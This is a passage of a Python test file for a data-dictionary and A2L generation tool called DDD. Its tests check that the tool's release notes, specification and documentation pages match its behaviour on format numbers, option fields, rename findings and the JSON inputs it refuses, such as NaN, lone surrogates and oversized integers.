        assert "is rounded outward where it is rounded at all" not in self.SPEC_TEXT


class TestWhatTheArtefactsAndTheConceptPageNoLongerOverstate:
    """The retain macro beside two excerpts, and what the concept page says a preview says."""

    ARTEFACTS = flattened(PAGES["docs/generated_artefacts.rst"])
    CONCEPT = flattened(PAGES["docs/concept.rst"])

    def test_the_retain_macro_is_said_beside_two_excerpts_that_show_it(self) -> None:
        assert (
            "So is the ``DDD_RETAIN`` before each definition, a macro the file defines empty "
            "unless the build defines it first, which a build linking with ``--gc-sections`` on "
            "ELF does"
        ) in self.ARTEFACTS

    def test_the_concept_page_says_the_fix_says_so_and_nothing_of_a_preview(self) -> None:
        assert "the fix a finding carries says so in its title" in self.CONCEPT
        assert "the preview of each says so" not in self.CONCEPT


class TestWhatTheReleaseNoteSaysOfBranchFive:
    """Three claims of the unreleased entries, each held to what a run showed: what a baseline
    0.11.0 archived meets, which cmake step prints ``byte-order-defaulted``, and the fields and
    figures the a2l's entries name."""

    TEXT = flattened(UNRELEASED)

    def test_a_baseline_of_0_11_0_meets_the_member_blocks_as_changed_a2l(self) -> None:
        assert (
            "so `ddd compare` against a baseline 0.11.0 archived reports `changed-a2l` once for "
            "every such leaf"
        ) in self.TEXT
        assert (
            "so `ddd check --baseline --strict` of a project unchanged since passes with 0.11.0 "
            "and exits 1 after the upgrade, its four warnings made errors"
        ) in self.TEXT

    def test_the_info_is_said_of_the_cmake_steps_that_write_an_a2l(self) -> None:
        assert (
            "A cmake build with no `BYTE_ORDER` prints it from the generation of a build of one "
            "step and from the step that writes the a2l after the link with `ADDRESS_MAP`, and "
            "from no step of a build with `ADDRESSES_FROM_IMAGE`, whose a2l takes the image's "
            "byte order"
        ) in self.TEXT
        assert "printed on a pre-link run of a two step cmake flow" not in self.TEXT

    def test_the_uint64_end_is_spelled_as_the_a2l_writes_it(self) -> None:
        from ddd.models import format_number

        written = format_number(float(2**64 - 1))
        assert written == "1.8446744073709552e+19"
        assert f"as `{written}` for the `uint64`" in self.TEXT
        assert "1.8446744073709552e19" not in self.TEXT

    def test_the_method_name_order_puts_every_other_calibration_object_after_the_axes(
        self,
    ) -> None:
        assert (
            "measurements first, then axes, then the other calibration objects, parameters, "
            "value blocks, curves and maps together in the dictionary's order"
        ) in self.TEXT
        assert "then axes, then curves and maps, a member's" not in self.TEXT

    def test_every_field_the_a2l_options_gained_is_named_where_it_stands(self) -> None:
        from ddd.backends.a2l.options import A2lOptions

        names = [field.name for field in dataclasses.fields(A2lOptions)]
        assert names == [
            "byte_order",
            "alignment_cap",
            "version",
            "addresses",
            "links",
            "has_address_source",
            "left_out",
            "module_fragment",
        ]
        assert (
            "gains five fields in this release: `module_fragment`, `links`, which a member's "
            "`SYMBOL_LINK` below is written from, `alignment_cap`, which `MOD_COMMON`'s "
            "alignments below are, `left_out`, named above, and `has_address_source`, which "
            "says whether the run had a source of addresses"
        ) in self.TEXT
        assert "gains three fields in this release" not in self.TEXT
        assert (
            "`A2lOptions` also gains `has_address_source`, for the comment under `ASAP2_VERSION`"
        ) in self.TEXT

    def test_the_positions_the_a2l_options_took_in_0_11_0_bind_otherwise(self) -> None:
        from ddd.backends.a2l.options import A2lOptions, ByteOrder

        shifted = A2lOptions(ByteOrder.BIG, "1 61", {"X": 1}, {"Y": ("X", 4)})  # type: ignore[arg-type]
        assert shifted.alignment_cap == "1 61"
        assert shifted.version == {"X": 1}
        assert shifted.addresses == {"Y": ("X", 4)}
        assert (
            "`alignment_cap` stands second, after `byte_order`, and `links`, `has_address_source`, "
            "`left_out` and `module_fragment` after `addresses`, so code that builds the options "
            'by position meets them there: in `A2lOptions(ByteOrder.BIG, "1 61")` the version '
            "0.11.0 took second is taken for `alignment_cap`, in a third position the addresses "
            "0.11.0 took there are taken for `version`, and in a fourth, which 0.11.0 refused, "
            "they are the `addresses`"
        ) in self.TEXT
        assert "is taken for `alignment_cap`." not in self.TEXT


class TestWhatTheReleaseNoteSaysOfBranchSix:
    """The migrations of how a delivery is judged that the branch's entries owe a reader: a
    nested array whose size is spelled another way, a component read alone whose outputs are
    graded as read and which `ddd check --baseline` now reads under the floor too, and where a
    file holding only a name is refused and as what."""

    TEXT = flattened(UNRELEASED)

    def test_a_nested_array_spelled_another_way_at_its_size_is_said_with_its_migration(
        self,
    ) -> None:
        assert (
            "a nested array of another size or of its size spelled another way, `[2]` as "
            '`["N"]` where `N` is 2'
        ) in self.TEXT
        assert (
            "A nested array whose size a constant names where a number did, or the other way, is "
            "accepted the same way, or keeps the spelling of the baseline."
        ) in self.TEXT

    def test_an_output_of_a_component_read_alone_is_said_to_be_graded_as_read(self) -> None:
        for said in (
            "**An output a component drops or changes is graded as one somebody reads, an input "
            "it stops reading stops nothing, and a component is read the same way by every "
            "command.**",
            "and every grade that waits on a reader takes an output of it as read, with a message "
            "that does not claim to know a reader",
            "Renamed with its id kept, given a condition or another one, or turned `volatile`, it "
            "is now `renamed-read-object`, `narrowed-condition` or `changed-interface`, each an "
            "error, where it was the warning `renamed-object`, `changed-condition` or "
            "`changed-storage`",
            "a measurement's limits widened are now the warning `widened-limits`, where they were "
            "silent, and narrowed the info `narrowed-read-limits`, where they were the warning "
            "`narrowed-limits`",
            "An object it declares `local` keeps the grades of an object nobody reads",
            "and a supplier whose gate passed the rename, the condition, the `volatile` or the "
            "wider range of an output, and stops or warns on it now, relaxes the new id for that "
            "delivery",
        ):
            assert said in self.TEXT, said
        assert "**An output a component drops stops a comparison, an input it stops" not in (
            self.TEXT
        )

    def test_a_members_limits_are_said_to_be_held_back_beside_its_variables_interface(
        self,
    ) -> None:
        for said in (
            "The tolerance and the rule that limits are not told beside a changed interface are "
            "as they were, and this release holds a member's limits back beside a change to its "
            "variable's interface as well: its kind, whether it is local, its type, its shape or "
            "where its members lie, which is told once, at the variable, as a "
            "`changed-interface`.",
            "A delivery that moved a member's limits and changed one of those meets the "
            "`changed-interface` alone, and the limits are told again once it is resolved.",
        ):
            assert said in self.TEXT, said

    def test_check_baseline_reads_a_component_baseline_under_the_floor_too(self) -> None:
        assert (
            "`ddd compare`, `ddd check --baseline` without `--standalone` and the Compare tab now "
            "read such a baseline under the floor"
        ) in self.TEXT
        assert (
            "a project checked against a component file with an input exited 1 on it, and exits 0"
        ) in self.TEXT

    def test_a_file_holding_only_a_name_is_refused_as_what_each_reader_refuses_it_as(
        self,
    ) -> None:
        assert (
            "it is refused as `schema` wherever it is given as a delivery to compare: either side "
            "of `ddd compare`, the baseline of `ddd check --baseline` and the tab's baseline"
        ) in self.TEXT
        assert (
            "as the file `ddd check` itself reads it stays refused as `file-kind`, the refusal it "
            "always met"
        ) in self.TEXT
        assert "on either side of `ddd compare` and `ddd check --baseline`, and in the tab" not in (
            self.TEXT
        )


class TestWhatThePagesSayOfFormat10:
    """A leaf's display identifier is a path in the dumped dictionary, which format 10 lets it be;
    the pages that state the format the tool writes state the one it writes."""

    SPEC_TEXT = flattened(SPEC)
    DICTIONARY = flattened(PAGES["docs/data_dictionary.rst"])

    def test_spec_and_the_dictionary_page_state_the_format_the_tool_writes(self) -> None:
        from ddd.ir import DICTIONARY_FORMAT

        written = str(DICTIONARY_FORMAT)
        assert re.findall(r"Its `format` is `(\d+)`", self.SPEC_TEXT) == [written]
        assert re.findall(r"its own format \(`format`, today `(\d+)`\)", self.SPEC_TEXT) == [
            written
        ]
        assert re.findall(r"currently ``(\d+)``", self.DICTIONARY) == [written]

    def test_a_leafs_display_identifier_is_said_to_be_a_path(self) -> None:
        assert (
            "and its `display_identifier` the member's own, or the path that the members above "
            "it compose ([section 3.7](#37-type-description)), as `V[1].J.b`: identifiers joined "
            "by dots, each with its indices"
        ) in self.SPEC_TEXT
        assert "are the member's own. `types` lists the" not in self.SPEC_TEXT
        assert (
            "Format 10 lets a leaf's ``display_identifier`` be a path of identifiers, "
            "``V[1].J.b``, which a member naming a structure composes for every leaf below it; a "
            "format 9 dictionary holds at most one identifier there, and reads back unchanged"
        ) in self.DICTIONARY

    def test_the_release_note_says_a_baseline_dumped_again_clears_and_what_0_11_0_reads(
        self,
    ) -> None:
        text = flattened(UNRELEASED)
        assert (
            "its four warnings made errors; dumping the baseline again with this version clears"
            in (text)
        )
        assert (
            "The dumped dictionary is format 10, for the display identifier a leaf takes from a "
            "member above it, a path of identifiers where format 9 held one; a format 9 dictionary "
            "reads back unchanged, and 0.11.0, which reads up to format 9, refuses a format 10 one "
            "as the dictionary of a newer DDD"
        ) in text


def format_statements_of(text: str) -> tuple[list[tuple[int, str]], list[int]]:
    """Every number the text states as a document's format, and which of them no rule places.

    A statement is found by what surrounds a number - ``format 3``, ``format `1``` in either
    spelling, ``` `format` is `10` ```, ``stamped `2``` and the numbers of the build record's
    ``format`` row - and not by the sentences the specification uses today, so a statement in
    other words is found too. Each is then placed by a rule naming what it states: a pair of
    the rule's name and the number. What no rule places is returned by the offset of its number,
    for the guard to fail on.
    """
    found: dict[int, int] = {}
    for finder in (
        r"[Ff]ormat `?(\d+)`?\b",
        r"`format`[^.|`]{0,20}`(\d+)`",
        r"\bstamped `?(\d+)`?",
    ):
        for match in re.finditer(finder, text):
            found[match.start(1)] = int(match.group(1))
    for row in re.finditer(r"\| `format` \|([^|]*)\|", text):
        for number in re.finditer(r"`(\d+)`", row.group(1)):
            found[row.start(1) + number.start(1)] = int(number.group(1))
    rules = (
        ("dictionary now", r"Its `format` is `(\d+)`"),
        ("dictionary now", r"\(`format`, today `(\d+)`\)"),
        ("dictionary older", r"(?:of|at) format (\d+) or older"),
        (
            "record collected, then given",
            r"\| `format` \| version of this document format, raised only when its shape changes; "
            r"`(\d+)`, or `(\d+)` for a record with an `origin`, which is the highest this "
            r"version understands",
        ),
        ("record collected", r"as no record of format `(\d+)` has"),
        ("record given", r"given description alone, and that record is stamped `(\d+)`"),
        (
            "record collected",
            r"shape of format `(\d+)` and is stamped `(\d+)`",
        ),
        ("record read", r"reads a record of format `(\d+)` and of format `(\d+)` alike"),
    )
    placed: list[tuple[int, str]] = []
    covered: set[int] = set()
    for name, pattern in rules:
        for match in re.finditer(pattern, text):
            for group in range(1, (match.lastindex or 0) + 1):
                covered.add(match.start(group))
                label = name.split(", then ")[group - 1] if ", then " in name else name
                placed.append((int(match.group(group)), label))
    return placed, sorted(found[offset] for offset in found.keys() - covered)


class TestEveryFormatNumberTheSpecStatesIsTheTools:
    """The specification names the version of each document the tool writes, and a raise of a
    constant that leaves one number behind has a reader written from the specification refuse
    every file the tool writes. Every statement is found in the specification, placed by what
    it states and held to the constant in the code, which no test types a number for; one the
    guard cannot place fails, so whoever writes a new statement places it here."""

    TEXT = flattened(SPEC)

    @staticmethod
    def _tools_formats() -> dict[str, int]:

        from ddd.build_info import BUILD_INFO_FORMAT, BuildInfo, build_info_text
        from ddd.ir import DICTIONARY_FORMAT

        def written(origin: Literal["collected", "given"]) -> int:
            record = build_info_text(BuildInfo(project="/p/project.ddd.json", origin=origin))
            return int(json.loads(record)["format"])

        assert written("given") == BUILD_INFO_FORMAT
        return {
            "dictionary now": DICTIONARY_FORMAT,
            "record given": written("given"),
            "record collected": written("collected"),
        }

    def test_every_statement_of_a_format_is_one_a_rule_places(self) -> None:
        placed, unplaced = format_statements_of(self.TEXT)
        assert not unplaced, (
            f"the specification states the format numbers {unplaced} in words no rule of "
            f"format_statements_of places: say which document each is the format of"
        )
        # Positive control: a scan that finds nothing places nothing and fails nothing.
        assert {label for _, label in placed} >= {
            "dictionary now",
            "dictionary older",
            "record collected",
            "record given",
            "record read",
        }

    def test_the_formats_it_says_the_tool_writes_are_the_formats_it_writes(self) -> None:
        tools = self._tools_formats()
        placed, _ = format_statements_of(self.TEXT)
        for number, label in placed:
            if label in tools:
                assert number == tools[label], (
                    f"the specification states {label} format {number}, and the tool writes "
                    f"{tools[label]}"
                )

    def test_the_formats_it_says_are_older_were_older(self) -> None:
        tools = self._tools_formats()
        placed, _ = format_statements_of(self.TEXT)
        older = [number for number, label in placed if label == "dictionary older"]
        assert older
        assert all(1 <= number < tools["dictionary now"] for number in older)

    def test_the_record_formats_it_says_are_read_are_the_ones_the_tool_reads(self) -> None:
        tools = self._tools_formats()
        placed, _ = format_statements_of(self.TEXT)
        read = sorted(number for number, label in placed if label == "record read")
        assert read == list(range(tools["record collected"], tools["record given"] + 1))

    def test_a_statement_in_other_words_is_found_and_not_placed(self) -> None:
        for sentence in (
            "The dictionary is at format 11 today.",
            "A record is stamped `3` now.",
            "A reader refuses format `9`.",
        ):
            _, unplaced = format_statements_of(self.TEXT + " " + sentence)
            assert unplaced == [int(re.search(r"\d+", sentence).group())], sentence  # type: ignore[union-attr]
        assert format_statements_of(self.TEXT)[1] == []


class TestWhatARenameOfAnInstanceReportsOfItsDisplayIdentifiers:
    """A rename of a structured variable is each leaf's ``renamed-object`` and no
    ``changed-a2l`` for the instance's name at the head of a composed display identifier."""

    PAGE = flattened(PAGES["docs/comparing_deliveries.rst"])
    SPEC_TEXT = flattened(SPEC)

    def test_the_page_says_the_head_of_a_composed_identifier_is_not_a_second_finding(
        self,
    ) -> None:
        assert (
            "A structured variable renamed with its ``id`` kept is each leaf's ``renamed-object``, "
            "or ``renamed-read-object`` where a component reads the variable, and nothing more "
            "for the display identifiers a member composes, ``V.J.b`` becoming ``W.J.b``, "
            "since the instance's name at their head is the rename told again; an "
            "identifier that changed in any other way, or one a leaf's own member states, is "
            "still ``changed-a2l``"
        ) in self.PAGE

    def test_the_spec_says_it_of_changed_a2l(self) -> None:
        assert (
            "The instance's name at the head of a composed `display_identifier` is not a change "
            "of it, a rename of the variable being the leaf's `renamed-object` or "
            "`renamed-read-object`; one a leaf's own member states has no such head"
        ) in self.SPEC_TEXT


class TestWhatThePagesSayOfAnInitAndWhatItStores:
    """A scalar is the array it fills only when every element holds it, ``-0.0`` is not ``0.0``,
    and a literal no double has the bits for is refused where it is written."""

    SPEC_TEXT = flattened(SPEC)
    PAGE = flattened(PAGES["docs/comparing_deliveries.rst"])
    FORMATS = flattened(PAGES["docs/file_formats/index.rst"])

    def test_the_spec_says_when_a_scalar_is_the_array_and_which_zero_is_which(self) -> None:
        for sentence in (
            "A scalar is the array it fills only when every element of the array holds it: two "
            "tables that differ in any element, such as a square map and its transpose, are two "
            "initial values, and the finding names the first index where they part, the "
            "elements taken in the order C lays them out.",
            "A floating point `-0.0` is not `0.0`, since the sign bit is a stored byte, so an "
            "initial value changing from one to the other is a change; in an integer datatype "
            "`-0` is `0`.",
        ):
            assert sentence in self.SPEC_TEXT, sentence

    def test_the_spec_says_where_a_literal_that_rounds_to_zero_is_refused(self) -> None:
        for sentence in (
            "A literal that no `float64` holds either, such as `1e-400`, is refused where it is "
            "written (`json-syntax`) as `NaN` is, because the reader would otherwise take it for "
            "the zero it rounds to before this rule saw it; a zero in any spelling is kept.",
            "and a number whose digits are not zero but which the parser reads as zero, such as "
            "`1e-400`, is refused by name where it is written (`json-syntax`).",
        ):
            assert sentence in self.SPEC_TEXT, sentence

    def test_the_comparison_page_says_the_same_of_the_init(self) -> None:
        assert (
            "A scalar is the array it fills only when every element of the array holds it, so two "
            "tables that differ in any element - a square map and its transpose - are two "
            "initial values, and the finding names the first index they part at, in the order c "
            "lays the elements out. ``-0.0`` is not ``0.0``, since the sign bit is a stored "
            "byte, and changing one into the other is a change of the initial value; in an "
            "integer datatype ``-0`` is ``0``."
        ) in self.PAGE

    def test_the_file_format_page_says_such_a_number_is_refused(self) -> None:
        assert (
            "A number no double has the bits for, such as ``1e-400``, is refused where it is "
            "written, naming it, for a related reason: python would read it as zero before the "
            "rule that a non-zero initial value which its storage rounds to zero is "
            "``init-invalid`` could see it."
        ) in self.FORMATS


class TestEveryHomeOfTheBoundOfAnIndexSaysIt:
    """17:M2: a bracketed run of more digits than an index of a list can need is text in a
    pointer, to the grammar and to the sort key of a finding alike."""

    def test_the_grammar_of_a_pointer_says_it(self) -> None:
        source = flattened(Path(pointers_module.__file__ or "").read_text(encoding="utf-8"))
        assert "A bracketed run of more digits is no index, and the grammar reads it as text" in (
            source
        )

    def test_the_sort_key_of_a_finding_says_it(self) -> None:
        ordered = flattened(index_order.__doc__ or "")
        assert (
            "Nor is a bracketed run of more digits than an index can need "
            "(:data:`~ddd.pointers.INDEX_DIGITS`) one: it is text"
        ) in ordered


class TestEveryHomeSaysWhereTheReaderRefuses:
    """6:M3 and 6:M4: what python's reader takes and DDD's refuses is refused where it is
    written, a second byte order mark in DDD's words, and a whole number of more digits than
    python converts as ``schema`` at the number, nothing else of its file read."""

    SPEC_TEXT = flattened(SPEC)

    def test_spec_3_points_at_what_it_refuses(self) -> None:
        for claim in (
            "the file is refused (`json-syntax`) rather than read with the surviving value, the "
            "finding pointing at the key that is repeated.",
            "A file that is not valid UTF-8, that begins with a second byte order mark, or whose "
            "nesting exceeds the depth the parser accepts, is refused the same way",
            "So is a file spelling `NaN` or `Infinity`, which JSON does not define, the finding "
            "pointing at the value;",
        ):
            assert claim in self.SPEC_TEXT, claim

    def test_spec_3_refuses_a_number_of_more_digits_than_the_parser_converts(self) -> None:
        for claim in (
            "A whole number of more digits than the parser converts (4300 by default) is refused "
            "as `schema` where it is written, wherever it stands: no datatype holds it "
            "([section 3.3](#33-data-object-definition)), and none of its digits is read.",
            "Nothing else of its file is read either, so the file's other findings wait for the "
            "next run.",
        ):
            assert claim in self.SPEC_TEXT, claim

    def test_spec_3_says_where_a_refusal_has_no_place_to_point_at(self) -> None:
        assert (
            "Where the text after one of these refusals is not JSON, or nests deeper than the "
            "parser reads, there is no place to point at: the refusal is reported at the file, "
            "except a whole number past the parser's digits, for which the file is refused as its "
            "text stands - at the line and column where it stops being JSON, or for its nesting."
        ) in self.SPEC_TEXT

    def test_the_file_format_page_says_it(self) -> None:
        page = flattened(PAGES["docs/file_formats/index.rst"])
        for claim in (
            "``NaN``, ``Infinity`` and ``-Infinity``, which python's json reader would otherwise "
            "accept, are refused where they are written:",
            "An object that spells one key twice is refused at that key, since json would keep "
            "the last spelling in silence where a reader sees the first.",
            "A whole number of more digits than python converts, 4300 by default, is ``schema`` "
            "where it is written, since no datatype holds it, and nothing else of its file is "
            "read.",
            "A second mark after it is no json, and is refused at the start of the file.",
            "Where the text after one of these is itself not json, or nests too deeply to read, "
            "there is no place to point at, and the refusal is said of the file; for such a whole "
            "number it is the text that is refused then, where it stops being json, or for its "
            "nesting.",
        ):
            assert claim in page, claim

    def test_the_check_reference_says_it(self) -> None:
        page = flattened(PAGES["docs/consistency_checks.rst"])
        for claim in (
            "A finding about json DDD refuses - a key spelled twice, ``NaN`` - points at the key "
            "or the value it refuses as well. One about text that is no json at all carries a "
            "line and a column instead, the place the parser stopped at, because there is no "
            "document to give a pointer into; or neither, at the file, where the text is not "
            "utf-8, nests deeper than the parser reads, or is no json past a refusal, which then "
            "has no place to point at:",
            "or it is json DDD refuses: an object spelling one key twice, ``NaN``, ``Infinity``, "
            "a number no double holds, a string holding a lone surrogate, or a second byte order "
            "mark. The finding carries the line "
            "and the column the parser stopped at, or the pointer of the key or the value it "
            "refuses; or neither, at the file, where the text is not utf-8 (the message names the "
            "byte), nests too deeply to read, or is no json past a refusal, which then has no "
            "place to point at.",
            "on a whole number of more digits than python converts, at the number, the rest of "
            "its file not read,",
        ):
            assert claim in page, claim

    def test_the_data_contracts_page_shows_where_an_infinity_is_refused(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
    ) -> None:
        """The page's transcript is an illustration, which the transcripts do not run: run here,
        over a file holding ``Infinity`` as a limit, as its comment says."""
        page = PAGES["docs/data_contracts.rst"]
        assert "so the loader refuses them explicitly, where they are written, before" in (
            flattened(page)
        )
        shown = next(line.strip() for line in page.splitlines() if "infinity.ddd.json#" in line)
        declaration = {
            "scope": "local",
            "definition": {
                "kind": "measurement",
                "name": "X",
                "datatype": "float32",
                "volatile": False,
                "limits": {"min": 0, "max": "@@"},
            },
        }
        text = json.dumps({"component": {"name": "A", "interface": [declaration]}})
        (tmp_path / "infinity.ddd.json").write_text(text.replace('"@@"', "Infinity"))
        monkeypatch.chdir(tmp_path)
        assert main(["check", "infinity.ddd.json"]) == 1
        assert capsys.readouterr().err.splitlines()[0] == shown

    def test_the_reading_says_every_reader_is_refused_in_the_loaders_words(self) -> None:
        said = flattened(loading_module.parse_json_text.__doc__ or "")
        assert (
            "Two refusals python's reader words for a programmer are said in DDD's sentences, the "
            "loader's, so every reader says of them what ``ddd check`` says: a whole number of "
            "more digits than python converts (:func:`_read_whole`), and a byte order mark the "
            "text begins with (:data:`_BYTE_ORDER_MARK`)."
        ) in said

    @pytest.mark.parametrize(
        ("home", "claim"),
        [
            (
                "the look",
                "Whether ``text`` holds a run of more ascii digits than python converts to an "
                "integer (:func:`sys.get_int_max_str_digits`): the only text in which "
                ":func:`_read_whole` can refuse a whole number, so that every other text's whole "
                "numbers are read by python's own reader, with no call each, where the hook asked "
                "of every one read a document of a million of them in nearly three times the time.",
            ),
            (
                "the look",
                "One look at the whole text, as for a lone surrogate "
                "(:func:`_spells_a_surrogate`): encoded, every byte but an ascii digit read as a "
                "space (:data:`_DIGITS_AS_ZEROS`), and the run looked for as one string of zeros, "
                "which a byte of a character beyond ascii, a lone surrogate's among them, always "
                "breaks.",
            ),
            ("the look", "Under no bound there is no run to look for."),
            (
                "the hook",
                "Asked of a text alone where it holds a run of that many digits "
                "(:func:`_holds_too_many_digits`).",
            ),
            (
                "the loader",
                "# One more says whether a whole number of it can have more digits than python "
                "converts, and # only then is each counted by the hook; bytes, which json may "
                "decode from another encoding, # every time.",
            ),
            (
                "the loader",
                '"""Every byte as :func:`_holds_too_many_digits` reads it: an ascii digit as '
                '``0``, and every other byte as a space."""',
            ),
        ],
        ids=["why", "how", "no-bound", "the-hook-asked", "the-reading's-comment", "the-table"],
    )
    def test_only_a_text_holding_a_long_run_has_its_whole_numbers_counted(
        self, home: str, claim: str
    ) -> None:
        """6:M3: what the look before the reading says, in its docstring, the hook's, the
        reading's comment and the table's."""
        homes = {
            "the look": loading_module._holds_too_many_digits.__doc__,
            "the hook": loading_module._read_whole.__doc__,
            "the loader": inspect.getsource(loading_module),
        }
        assert claim in flattened(homes[home] or "")

    def test_the_loader_says_it(self) -> None:
        said = flattened(loading_module.parse_json.__doc__ or "")
        for claim in (
            "is refused where it is written, which a second parse finds (:func:`_first_refusal`), "
            "in the words every reader of :func:`parse_json_text` is given;",
            "So is a whole number of more digits than python converts, as ``schema`` and in the "
            "loader's own words:",
            "Where there is no document past it to point into, the text is refused as it stands, "
            "never the number at the file (:func:`_refused_where`).",
        ):
            assert claim in said, claim


class TestEveryHomeRefusesALoneSurrogate:
    """6:M5, decision 17.3: a string holding half of a surrogate pair alone is refused where it
    is written, by the parser every reader of a description reads with, and a key holding one is
    named at the object holding it."""

    def test_spec_3_says_it(self) -> None:
        assert (
            "A string holding a lone surrogate - one half of the pair of `\\u` escapes JSON writes "
            'for a character beyond the basic plane, without the other, as in `"\\ud83d"` - is '
            "refused where it is written (`json-syntax`), and a key holding one is named at the "
            "object holding it: no UTF-8 text holds that half, so no file, report or answer DDD "
            "writes could carry it."
        ) in flattened(SPEC)

    def test_the_file_format_page_says_it(self) -> None:
        assert (
            "A string holding one half of a surrogate pair without the other, an escape such as "
            "``\\ud83d`` alone, is refused where it is written as well, and a key holding one "
            "is named at the object holding it: python's reader keeps the half, and no utf-8 text "
            "holds it, so no file, report or answer DDD writes could carry it."
        ) in flattened(PAGES["docs/file_formats/index.rst"])

    def test_the_reading_says_it(self) -> None:
        assert (
            "Stricter than python's own reader four times over: ``NaN`` and ``Infinity`` are "
            "refused, so is a magnitude no double has (``1e-400``), so is an object spelling one "
            "key twice, and so is a string holding a lone surrogate (the hooks say why)."
        ) in flattened(loading_module.parse_json_text.__doc__ or "")
        assert (
            "a key spelled twice, ``NaN``, a number no double holds, a lone surrogate - is refused "
            "where it is written"
        ) in flattened(loading_module.parse_json.__doc__ or "")

    def test_the_reader_says_where_it_places_one(self) -> None:
        refused_key = flattened(loading_module._RefusedKeyError.__doc__ or "")
        assert (
            "Or a string the key's value holds, at the indexes ``under`` it - the value itself "
            "where there are none - which is no refusal of the key: its reason does not name the "
            "key (``of_key``)."
        ) in refused_key
        located = flattened(loading_module._located.__doc__ or "")
        for claim in (
            "Nor is one holding a lone surrogate, which no report, answer or file carries "
            "(:func:`_lone_surrogate`).",
            "The finding is then at the object holding the key, and says which key it means, by "
            "its escape",
        ):
            assert claim in located, claim

    def test_the_reader_says_a_refusal_it_cannot_place_is_the_files(self) -> None:
        assert (
            "So is a refusal of a hook the second parse cannot hold, a ``ValueError`` naming no "
            "place for it, which would otherwise end the run in a traceback: said at the file, in "
            "the words of the refusal the reading raised."
        ) in flattened(loading_module._refused_where.__doc__ or "")


class TestEveryHomeSaysABlockHoldsWhatItsWritersCarry:
    """6:M5(b), (c) and (d): a number python's reader takes for infinity in an ``extensions``
    block, and a whole number past 64 bits there, are ``schema`` where they are written, a block
    nested past DDD's depth for a value is ``schema`` at the block, and a factor or an offset is
    held to 64 bits, as every integer a description states is."""

    SPEC_TEXT = flattened(SPEC)

    def test_spec_3_11_says_what_a_block_holds(self) -> None:
        for claim in (
            "A block, on a definition or on the project, holds only what the dictionary carries, "
            "whoever reads it: a number too large for the parser's floating point, such as "
            "`1e400`, which reads as infinity, and a whole number past 64 bits are each `schema` "
            "where they are written, and a block nesting more than 64 levels of arrays and "
            "objects, its own among them, is `schema` at the block - the bound and the depth an "
            "`init` is held to ([section 3.3](#33-data-object-definition)).",
            "Each is refused before the plugin's model reads the block, and in a read that runs "
            "no plugin as well.",
        ):
            assert claim in self.SPEC_TEXT, claim

    def test_spec_3_3_holds_a_factor_an_offset_and_a_block_s_whole_number_to_64_bits(self) -> None:
        assert (
            "Every integer a description states - an initial value, a limit, an enumerator's "
            "value, a constant, a dimension, a conversion's `factor` or `offset`, a whole number "
            "in an `extensions` block - fits 64 bits; a larger one is `schema` where it is "
            "written, because no datatype could hold it, rather than read as the floating point "
            "number nearest it or carried as its digits."
        ) in self.SPEC_TEXT

    def test_the_pages_say_what_a_block_holds(self) -> None:
        for page, claim in (
            (
                "docs/plugins.rst",
                "Whoever reads it, a block holds only what the dictionary carries: a number too "
                "large for a double, such as ``1e400``, which python's reader takes for infinity, "
                "and a whole number past 64 bits are each ``schema`` where they are written, and a "
                "block nesting more than 64 levels of arrays and objects, its own among them, is "
                "``schema`` at the block - each before the plugin's model is asked, so that a "
                "model's ``float`` is never handed an infinity, nor its ``int`` a number no "
                "datatype holds.",
            ),
            (
                "docs/data_contracts.rst",
                "Every number DDD reads - a limit, an initial value, a conversion factor or "
                "offset, a number in a plugin's ``extensions`` block - is refused if it is "
                "infinite or NaN.",
            ),
            (
                "docs/data_contracts.rst",
                "A literal such as ``1e400``, whose exponent puts it past every double, is json, "
                "and python's reader takes it for infinity: it is refused where it is written all "
                "the same, as ``schema``. No model of DDD reads an "
                "``extensions`` block, so the loader looks at every number in one itself, before "
                "the plugin's model does, which would take infinity as a ``float`` and leave the "
                "dictionary to write it as ``null``. A whole number in a block is held to 64 bits "
                "as well, as every integer a description states is.",
            ),
            (
                "docs/data_dictionary.rst",
                "They hold of a plugin's ``extensions`` blocks too: no number in the dictionary "
                "is infinite, which the dump would have written as ``null``, and none is a whole "
                "number past 64 bits, since ``ddd check`` refuses either where it is written. A "
                "whole number is written as its digits, so a consumer keeps one of 64 bits whole, "
                "as DDD does, rather than reading it as a double.",
            ),
            (
                "docs/file_formats/variable_definition.rst",
                "Settings for each named :doc:`plugin <../plugins>`, keyed by plugin name and "
                "validated against its own model, a number that reads as infinity, a whole number "
                "past 64 bits and a block nested more than 64 levels deep refused first.",
            ),
            (
                "docs/file_formats/project.rst",
                "Settings for each named :doc:`plugin <../plugins>`, keyed by plugin name and "
                "validated against its own model, a number that reads as infinity, a whole number "
                "past 64 bits and a block nested more than 64 levels deep refused first.",
            ),
            (
                "docs/consistency_checks.rst",
                "and on an ``extensions`` block holding a number python's reader takes for "
                "infinity, such as ``1e400``, or a whole number past 64 bits, each at the number, "
                "or nesting more than 64 levels of arrays and objects, at the block.",
            ),
            (
                "docs/file_formats/conversions.rst",
                "A whole number written for either fits 64 bits, as every integer a description "
                "states does: a larger one is refused where it is written, rather than read as the "
                "float nearest it, which is a number its author did not write.",
            ),
        ):
            assert claim in flattened(PAGES[page]), (page, claim)

    def test_the_models_say_it(self) -> None:
        common = flattened(Path(common_module.__file__ or "").read_text(encoding="utf-8"))
        for claim in (
            "An ``init`` is held to it (:data:`~ddd.models.InitValue`), and so is an "
            "``extensions`` block, which the loader holds to it before any plugin's model reads "
            "it.",
            "A finite number, and a whole one written for it held to 64 bits.",
            "A whole number past 64 bits is refused as every integer a description states is "
            "(:func:`within_64_bits`): a float takes one as the float nearest it, so an "
            "``offset`` of ``18446744073709551617`` was read as ``1.8446744073709552e+19``, a "
            "number its author did not write, which the dump and the a2l then carried.",
            "A float that stands alone, with no int arm before it, is guarded the same way "
            "(:data:`Real`), and so is a whole number of an ``extensions`` block, which no model "
            "of DDD reads: the loader asks this of it.",
        ):
            assert claim in common, claim
        refusals_source = flattened(
            Path(refusals_module.__file__ or "").read_text(encoding="utf-8")
        )
        for claim in (
            "The loader says it too of a number in an ``extensions`` block, which no model of DDD "
            "reads, at the number.",
            "``sentence``, and after it ``value`` as the file spells it, as a finding of the "
            "models quotes what it refuses: for a refusal the loader makes beside the models, of a "
            "value no model reads, so that it reads as theirs do.",
        ):
            assert claim in refusals_source, claim

    def test_the_loader_says_how_deep_a_block_is_held_and_why(self) -> None:
        """The depth is DDD's own, below the two that gave up on a block."""
        assert (
            "That depth is DDD's own, and sits below the two that gave up on such a block: the "
